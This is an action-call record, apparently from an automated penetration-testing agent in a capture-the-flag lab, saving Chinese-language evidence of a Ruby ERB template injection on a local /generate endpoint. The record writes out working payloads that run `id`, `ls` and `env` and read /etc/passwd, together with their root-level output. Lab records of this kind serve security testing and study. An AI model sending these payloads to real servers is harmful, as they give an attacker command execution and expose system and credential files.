# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"ERB 模板注入 (SSTI) 已确认并升级为远程命令执行，目标 POST http://127.0.0.1:4567/generate，参数 sentence，Content-Type: application/x-www-form-urlencoded。\n\n1) 求值验证：sentence=\u003c%= 7*7 %\u003e → 200，回显 \u003cp\u003e49\u003c/p\u003e；对照 sentence={{7*7}} / ${7*7} / #{7*7} 全部原样回显不执行，证明模板引擎为 Ruby ERB 且输入被作为模板代码执行。\n2) 命令执行：sentence=\u003c%= `id` %\u003e → 回显 uid=0(root) gid=0(root) groups=0(root)，以 root 身份执行 shell。\n3) 文件读取：sentence=\u003c%= File.read('/etc/passwd') %\u003e → 回显完整 /etc/passwd（root:x:0:0:root:/root:/bin/bash ... _apt:x:100:65534）。\n4) 路径：sentence=\u003c%= Dir.pwd %\u003e → 回显 /app。\n5) 列目录：sentence=\u003c%= `ls` %\u003e → 回显 Dockerfile、Gemfile、Gemfile.lock、app.rb、flag.txt（存在 /app/flag.txt）。\n6) 环境变量：sentence=\u003c%= `env` %\u003e → 回显 PATH、HOSTNAME=8ce5eed58bfb、RUBY_VERSION=3.1.2、GEM_HOME=/usr/local/bundle、FLAG=、HOME=/root、RACK_ENV=development；其中 FLAG 为空。\n控制含义：已获得服务器 root 命令执行能力，flag 位于容器 /app/flag.txt，可直接通过 ERB 读取；下一任务 4 读取该文件取 flag。","evidence_id":"payload_exec","identifier":"erb_ssti_rce_evidence","state_delta":"{\"nodes\": [{\"id\": \"xss_4567\", \"type\": \"vulnerability\", \"attributes\": {\"node\": \"xss_4567\", \"executed\": \"true\", \"type\": \"SSTI/RCE (Ruby ERB)\", \"endpoint\": \"http://127.0.0.1:4567/generate\", \"payload\": \"sentence=\u003c%= `id` %\u003e\", \"impact\": \"root remote command execution, /etc/passwd read, /app/flag.txt present\"}}, {\"id\": \"host_container_app\", \"type\": \"host\", \"attributes\": {\"hostname\": \"8ce5eed58bfb\", \"workdir\": \"/app\", \"ruby\": \"3.1.2\", \"user\": \"root\"}}, {\"id\": \"file_flag_txt\", \"type\": \"artifact\", \"attributes\": {\"path\": \"/app/flag.txt\", \"exists\": \"true\"}}], \"edges\": [{\"from\": \"endpoint_generate\", \"type\": \"has_vulnerability\", \"to\": \"xss_4567\"}, {\"from\": \"xss_4567\", \"type\": \"enables\", \"to\": \"host_container_app\"}]}","tool_name":"do_http_request"}
```

